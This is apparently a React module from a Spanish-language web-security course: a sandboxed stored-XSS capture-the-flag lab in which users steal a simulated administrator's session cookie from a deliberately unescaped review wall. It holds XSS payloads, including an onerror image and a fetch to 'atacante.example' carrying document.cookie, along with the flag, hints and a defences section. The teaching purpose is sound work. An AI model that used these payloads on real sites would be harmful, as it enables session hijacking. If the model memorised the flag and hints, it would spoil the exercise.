import { useEffect, useRef, useState } from 'react';
import type { ChallengeProps, DayModule } from '../types';
import { Feedback, Panel } from '../kit/ui';
import { prelude } from '../kit/xss';
import { md } from '../kit/Blocks';

const FLAG = 'FLAG{x55_r0b4_c00k13s_s1n_h77p0nly}';
const ADMIN_COOKIE = `sesion_admin=${FLAG}`;
const MY_COOKIE = 'sesion=lucia-7f3a90';

interface Comment {
  name: string;
  text: string;
}

function page(who: 'admin' | 'tu', comments: Comment[], filter: boolean) {
  const clean = (s: string) => (filter ? s.replace(/<\/?script[^>]*>/gi, '') : s);
  // ⚠️ Vulnerable a propósito: los comentarios se insertan en el HTML sin escapar.
  const body = comments.map((c) => `<div class="c"><b>${clean(c.name)}</b><p>${clean(c.text)}</p></div>`).join('\n');
  // Al cargar, el laboratorio cuenta qué etiquetas HTML han aparecido dentro de los comentarios.
  const probe = `document.addEventListener('DOMContentLoaded',function(){var t=[];document.querySelectorAll('.c p *, .c b *').forEach(function(e){t.push(e.tagName.toLowerCase())});parent.postMessage({lab:'xss',t:'html',d:t.join(',')},'*')});`;
  return `<!doctype html><html><head><meta charset="utf-8">
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:">
<script>${prelude(who, who === 'admin' ? ADMIN_COOKIE : MY_COOKIE)}${probe}</script>
<style>body{font:15px/1.4 system-ui,sans-serif;margin:12px;color:#1a1714;background:#fff}.c{border-bottom:1px solid #eee;padding:8px 0}.c p{margin:4px 0 0}h3{margin:0 0 6px}small{color:#777}</style>
</head><body><h3>Opiniones de pacientes</h3><small>${who === 'admin' ? 'Moderando como administrador' : 'Vista previa'}</small>
${body}
</body></html>`;
}

/* ---------- Constructor de comentarios: piezas para no tener que escribir HTML a mano ---------- */
const WRAPS = [
  { id: 'b', label: '<b> … </b>', make: (x: string) => `<b>${x}</b>`, why: 'Etiqueta de **negrita**. Si sale en negrita, el muro mete tu texto como HTML sin escaparlo.' },
  { id: 'script', label: '<script> … </script>', make: (x: string) => `<script>${x}</script>`, why: 'Etiqueta que contiene **JavaScript**: el navegador ejecuta lo que hay dentro.' },
  { id: 'img', label: '<img src=x onerror=" … ">', make: (x: string) => `<img src=x onerror="${x}">`, why: 'Una **imagen rota** (`x` no existe). Cuando falla al cargar, el navegador ejecuta el código de `onerror`.' },
] as const;
const ACTS = [
  { id: 'hola', label: 'hola', code: 'hola', why: 'Texto normal, para probar.' },
  { id: 'alert', label: 'alert(1)', code: 'alert(1)', why: 'Muestra una ventana de alerta: la prueba clásica de que **tu código se ejecuta**.' },
  { id: 'cookie', label: 'alert(document.cookie)', code: 'alert(document.cookie)', why: '`document.cookie` es la cookie de sesión de quien abre la página. La alerta sale… en **su** pantalla.' },
  { id: 'fetch', label: "fetch(…atacante… + document.cookie)", code: "fetch('https://atacante.example/?c=' + document.cookie)", why: 'Hace que ese navegador pida una URL de **tu servidor** con la cookie pegada al final.' },
] as const;

interface LogEntry { who: string; t: string; d: string }
interface Visit { text: string; filter: boolean; tags: string[]; exec: string[]; reqs: string[]; err: string }
type Coach = { kind: 'ok' | 'bad' | 'info'; text: string };

function coach(v: Visit): Coach {
  if (v.reqs.some((r) => r.includes(FLAG))) return { kind: 'ok', text: '¡La cookie del administrador ha llegado a tu servidor!' };
  if (v.reqs.length) return { kind: 'info', text: 'Ha llegado una petición a tu servidor… pero **sin la cookie**. Pega `document.cookie` al final de la URL.' };
  if (v.exec.length) {
    if (v.exec.some((m) => m.includes(FLAG)))
      return { kind: 'info', text: '¡Tu código ha leído la cookie del administrador! Pero la alerta ha salido en **su** pantalla: tú no la ves. Haz que te la **envíe** a tu servidor en vez de mostrarla.' };
    return { kind: 'info', text: '¡Tu JavaScript se ha ejecutado **en el navegador del administrador**! Ahora cambia la alerta por algo que lea su cookie.' };
  }
  if (v.err) return { kind: 'bad', text: `El navegador del administrador ha dado un error de JavaScript: "${v.err}". Revisa comillas y paréntesis.` };
  if (v.filter && /<script/i.test(v.text)) return { kind: 'bad', text: 'El filtro del nivel 2 ha **borrado** tu etiqueta `<script>`. Busca otra forma de ejecutar código sin esa palabra: piensa en una imagen rota.' };
  if (v.tags.length && /\(/.test(v.text)) return { kind: 'bad', text: 'El HTML se interpreta, pero tu código no se ha ejecutado: `<b>` solo da formato, el navegador **muestra** lo de dentro en vez de ejecutarlo.' };
  if (v.tags.length) return { kind: 'info', text: '¡Sale con formato! El muro inserta tu texto como **HTML sin escapar**. Si el navegador interpreta tus etiquetas… quizá también ejecute tu código.' };
  return { kind: 'bad', text: 'Se ha publicado como texto normal. Prueba a usar etiquetas HTML (elige un envoltorio en el constructor).' };
}

function Challenge({ onFlag, onFail, onExtra }: ChallengeProps) {
  const [comments, setComments] = useState<Comment[]>([
    { name: 'Marta', text: 'Muy amables, la Dra. Pérez es un sol ☀️' },
    { name: 'Jorge', text: 'Me quitaron el miedo al dentista. 10/10' },
  ]);
  const [text, setText] = useState('');
  const [wrap, setWrap] = useState<string | null>(null);
  const [act, setAct] = useState<string | null>(null);
  const [filter, setFilter] = useState(false);
  const [visit, setVisit] = useState(0);
  const [log, setLog] = useState<LogEntry[]>([]);
  const [server, setServer] = useState<string[]>([]);
  const [goals, setGoals] = useState({ html: false, exec: false, sent: false });
  const [tip, setTip] = useState<Coach | null>(null);
  const meRef = useRef<HTMLIFrameElement>(null);
  const adminRef = useRef<HTMLIFrameElement>(null);
  const cur = useRef<Visit | null>(null);
  const filterRef = useRef(filter);
  filterRef.current = filter;
  const cbs = useRef({ onFlag, onExtra, onFail });
  cbs.current = { onFlag, onExtra, onFail };

  useEffect(() => {
    function onMsg(e: MessageEvent) {
      const fromMe = e.source === meRef.current?.contentWindow;
      const fromAdmin = e.source === adminRef.current?.contentWindow;
      if (!fromMe && !fromAdmin) return;
      const m = e.data as { lab?: string; t: string; d: string };
      if (m?.lab !== 'xss' || m.t === 'cookie') return;
      const v = fromAdmin ? cur.current : null;
      if (m.t === 'html') {
        if (fromAdmin && m.d) {
          if (v) v.tags = m.d.split(',');
          setGoals((g) => ({ ...g, html: true }));
        }
        return;
      }
      const who = fromAdmin ? 'admin' : 'tú';
      setLog((l) => [{ who, t: m.t, d: m.d }, ...l].slice(0, 30));
      if (v && m.t === 'jserror') v.err = m.d;
      if (fromAdmin && (m.t === 'alert' || m.t === 'request')) {
        v?.exec.push(m.d);
        setGoals((g) => ({ ...g, html: true, exec: true }));
        cbs.current.onExtra('exec');
        if (filterRef.current) cbs.current.onExtra('filter');
      }
      if (m.t === 'request') {
        setServer((s) => [m.d, ...s].slice(0, 20));
        if (fromAdmin) {
          v?.reqs.push(m.d);
          if (m.d.includes(FLAG)) {
            setGoals({ html: true, exec: true, sent: true });
            cbs.current.onFlag(FLAG);
          }
        }
      }
    }
    window.addEventListener('message', onMsg);
    return () => window.removeEventListener('message', onMsg);
  }, []);

  // Un segundo y medio después de que el admin abra la página, el "entrenador" comenta qué ha pasado.
  useEffect(() => {
    if (!visit) return;
    const id = window.setTimeout(() => {
      const v = cur.current;
      if (!v) return;
      const c = coach(v);
      setTip(c);
      if (!v.exec.length && /[(]/.test(v.text)) cbs.current.onFail();
    }, 1500);
    return () => window.clearTimeout(id);
  }, [visit]);

  function pick(w: string | null, a: string | null) {
    setWrap(w);
    setAct(a);
    const W = WRAPS.find((x) => x.id === w);
    const A = ACTS.find((x) => x.id === a);
    const inner = A?.code ?? 'hola';
    setText(W ? W.make(inner) : inner);
  }

  function post() {
    if (!text.trim()) return;
    cur.current = { text, filter, tags: [], exec: [], reqs: [], err: '' };
    setComments((c) => [...c, { name: 'Lucía', text }]);
    setTip(null);
    setVisit((v) => v + 1);
  }

  const masked = (s: string) => s.replace(FLAG, 'FLAG{████████}');
  const W = WRAPS.find((x) => x.id === wrap);
  const A = ACTS.find((x) => x.id === act);
  const steps: [boolean, string][] = [
    [goals.html, 'Comprueba si el muro interpreta tu texto como HTML.'],
    [goals.exec, 'Consigue que se ejecute JavaScript en el navegador del administrador.'],
    [goals.sent, 'Haz que su cookie llegue a tu servidor.'],
  ];

  return (
    <>
      <Panel title="Tu objetivo, paso a paso">
        <ol className="xss-goals">
          {steps.map(([done, label], i) => (
            <li key={i} className={done ? 'is-done' : ''}>
              <span aria-hidden="true">{done ? '✓' : i + 1}</span> {label}
              <span className="sr-only">{done ? ' (conseguido)' : ''}</span>
            </li>
          ))}
        </ol>
      </Panel>

      <div className="grid2">
        <Panel title="Deja tu opinión" aside={<label className="row2 small"><input type="checkbox" className="switch" checked={filter} onChange={(e) => setFilter(e.target.checked)} /> Nivel 2: filtro</label>}>
          <p className="small muted" style={{ marginTop: 0 }}>Monta el comentario con piezas (o escríbelo tú abajo):</p>
          <div className="xss-builder">
            <span className="small"><b>1 · Envoltorio</b> (cómo entra en la página)</span>
            <div className="chips" role="group" aria-label="Envoltorio">
              {WRAPS.map((w) => (
                <button key={w.id} type="button" className="chip mono" aria-pressed={wrap === w.id} onClick={() => pick(wrap === w.id ? null : w.id, act)}>{w.label}</button>
              ))}
            </div>
            <span className="small"><b>2 · Contenido</b> (qué hace)</span>
            <div className="chips" role="group" aria-label="Contenido">
              {ACTS.map((a) => (
                <button key={a.id} type="button" className="chip mono" aria-pressed={act === a.id} onClick={() => pick(wrap, act === a.id ? null : a.id)}>{a.label}</button>
              ))}
            </div>
            {(W || A) && (
              <ul className="small xss-why">
                {W && <li>{md(W.why)}</li>}
                {A && <li>{md(A.why)}</li>}
              </ul>
            )}
          </div>
          <form onSubmit={(e) => { e.preventDefault(); post(); }}>
            <label className="field">
              <span>Tu comentario</span>
              <textarea className="input input--mono" rows={3} value={text} onChange={(e) => setText(e.target.value)} spellCheck={false} placeholder="Elige piezas arriba o escribe aquí" />
            </label>
            <button className="btn btn--accent" type="submit" disabled={!text.trim()}>Publicar</button>
          </form>
          {filter && <p className="small muted">El filtro del nivel 2 borra las etiquetas <code className="ic">&lt;script&gt;</code> antes de guardar el comentario.</p>}
          {tip && <Feedback kind={tip.kind}>{tip.text}</Feedback>}
        </Panel>
        <Panel title="Navegador del administrador (lo abre al moderar)">
          <iframe key={`a${visit}`} ref={adminRef} className="sandbox-frame" sandbox="allow-scripts" srcDoc={page('admin', comments, filter)} title="Muro visto por el administrador" />
          <p className="small muted" style={{ marginBottom: 0 }}>Su navegador tiene la cookie <code className="ic">sesion_admin</code>. Tú no puedes verla… directamente.</p>
        </Panel>
      </div>
      <div className="grid2">
        <Panel title="Tu servidor · atacante.example (peticiones recibidas)">
          {server.length === 0 ? (
            <p className="muted small" style={{ margin: 0 }}>Aún no ha llegado ninguna petición. Todo lo que el navegador de alguien intente enviar a una URL aparecerá aquí (sin salir realmente a Internet).</p>
          ) : (
            <ul className="trace">
              {server.map((s, i) => <li key={i} className="t-result"><code>{s}</code></li>)}
            </ul>
          )}
        </Panel>
        <Panel title="Lo que ha pasado en los navegadores">
          {log.length === 0 ? (
            <p className="muted small" style={{ margin: 0 }}>Aquí verás alertas, errores de JavaScript e intentos de enviar datos.</p>
          ) : (
            <ul className="trace">
              {log.map((l, i) => (
                <li key={i} className={l.t === 'jserror' ? 't-block' : l.t === 'request' ? 't-tool' : 't-think'}>
                  <b>{l.who} · {l.t === 'alert' ? 'alerta' : l.t === 'request' ? 'petición saliente' : l.t === 'nav' ? 'intento de navegar' : 'error de JS'}</b>
                  <code>{l.t === 'nav' ? 'En este laboratorio la navegación está bloqueada: usa fetch() o una imagen.' : l.who === 'admin' && l.t === 'alert' ? `${masked(l.d)} (la alerta sale en SU pantalla, no en la tuya)` : l.d}</code>
                </li>
              ))}
            </ul>
          )}
        </Panel>
      </div>
      <Panel title="Tu vista previa">
        <iframe key={`m${visit}`} ref={meRef} className="sandbox-frame" style={{ height: 180 }} sandbox="allow-scripts" srcDoc={page('tu', comments, filter)} title="Tu vista del muro" />
      </Panel>
    </>
  );
}

const day: DayModule = {
  mission: 'El administrador modera cada opinión nueva. Haz que su navegador ejecute tu código y te envíe su cookie.',
  intro: [
    {
      title: 'Cuando el contenido de otros es código',
      blocks: [
        { p: 'Una web de opiniones guarda lo que escribes y se lo enseña a los demás. Si lo mete en la página **sin escapar**, el navegador de cada visitante interpretará tu texto como HTML… y como JavaScript.' },
        { term: 'XSS', def: 'Cross-Site Scripting: conseguir que tu JavaScript se ejecute en la web de otro, en el navegador de sus usuarios.' },
        { p: 'Hay tres tipos: **almacenado** (se guarda, como hoy), **reflejado** (va en la URL) y **basado en DOM** (lo mete el propio JavaScript de la página).' },
      ],
    },
    {
      title: 'Por qué es grave',
      blocks: [
        { p: 'Tu script corre **con la identidad de la víctima** en esa web: puede leer lo que ella ve, hacer peticiones como ella o robar su cookie de sesión (si no es `HttpOnly`, día 8).' },
        { p: 'No hace falta saber mucho HTML. Un payload de XSS tiene dos piezas: un **envoltorio** que hace que el navegador ejecute algo, y un **contenido** con lo que quieres que haga.' },
        { code: '<b>hola</b>                  → negrita: el HTML se interpreta (pero no ejecuta nada)\n<script>alert(1)</script>    → ejecuta alert(1)\n<img src=x onerror="alert(1)"> → la imagen "x" no existe, falla y ejecuta onerror', title: 'Tres envoltorios típicos' },
        { term: 'Exfiltrar', def: 'sacar datos hacia un sitio que controla el atacante, por ejemplo con una petición a su servidor.' },
      ],
    },
    {
      title: 'Hoy, con red de seguridad',
      blocks: [
        { p: 'El muro se pinta dentro de un **iframe con sandbox** y una política CSP que bloquea cualquier conexión real: tu código se ejecuta de verdad, pero no puede tocar esta app ni salir a Internet. Lo que intente enviar aparecerá en "tu servidor".' },
        { quiz: { q: '¿En qué navegador se ejecuta un XSS almacenado?', options: ['En el servidor de la web', 'En el de cada persona que visite la página con el comentario', 'Solo en el del atacante'], answer: 1, explain: 'Por eso el objetivo de hoy es el navegador del administrador, que modera los comentarios.' } },
      ],
    },
  ],
  Challenge,
  flag: FLAG,
  hints: [
    'Empieza por el paso 1: envoltorio <b> con "hola". Si en el navegador del admin sale en negrita, el muro no escapa nada. Luego cambia el envoltorio por uno que contenga código.',
    '<b> solo da formato: lo de dentro se muestra, no se ejecuta. Para ejecutar JavaScript necesitas <script>… o, si el filtro lo borra, una imagen rota con onerror.',
    'alert(document.cookie) sí lee la cookie, pero la alerta sale en la pantalla del admin. Tienes que hacer que su navegador te la mande: elige el contenido fetch(…atacante…).',
  ],
  outro: [
    { h: 'Qué ha pasado' },
    { p: 'Tu comentario se guardó tal cual y el navegador del administrador lo interpretó como código: `onerror` o `<script>` se ejecutaron con su sesión, leyeron `document.cookie` y la mandaron a tu servidor. Con esa cookie podrías entrar como él (secuestro de sesión).' },
    { p: 'El filtro del nivel 2 no sirve de nada: hay cientos de formas de ejecutar JavaScript sin la palabra `script`. **No se filtra lo malo: se escapa todo.**' },
    {
      compare: {
        lang: 'js',
        badTitle: 'Pegar HTML del usuario',
        goodTitle: 'Escapar (o usar textContent)',
        bad: `muro.innerHTML += '<div><b>' + c.nombre + '</b><p>' +
                  c.texto + '</p></div>';`,
        good: `const p = document.createElement('p');
p.textContent = c.texto;   // < y > se muestran, no se interpretan
muro.append(p);
// React, Vue o Angular escapan por defecto: {c.texto}
// Si de verdad necesitas HTML: DOMPurify.sanitize(html)`,
      },
    },
    { h: 'Defensa en profundidad' },
    { list: ['Escapa la salida según el contexto (HTML, atributo, URL, JavaScript).', 'Cookies de sesión `HttpOnly`: el XSS ya no puede leerlas.', 'Content Security Policy sin `unsafe-inline`: bloquea scripts inyectados.', 'Nunca `innerHTML`, `dangerouslySetInnerHTML` o `v-html` con datos del usuario.'] },
  ],
  more: [
    { label: 'OWASP · XSS Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html' },
    { label: 'PortSwigger Academy · XSS', url: 'https://portswigger.net/web-security/cross-site-scripting', note: 'Laboratorios y una chuleta enorme de payloads.' },
    { label: 'Google XSS Game', url: 'https://xss-game.appspot.com/', note: 'Seis niveles para seguir practicando.' },
    { label: 'MDN · Content Security Policy', url: 'https://developer.mozilla.org/es/docs/Web/HTTP/CSP' },
  ],
  extras: [
    { id: 'exec', label: 'Tu código se ejecutó en el navegador del admin' },
    { id: 'filter', label: 'Te saltaste el filtro del nivel 2' },
  ],
};

export default day;
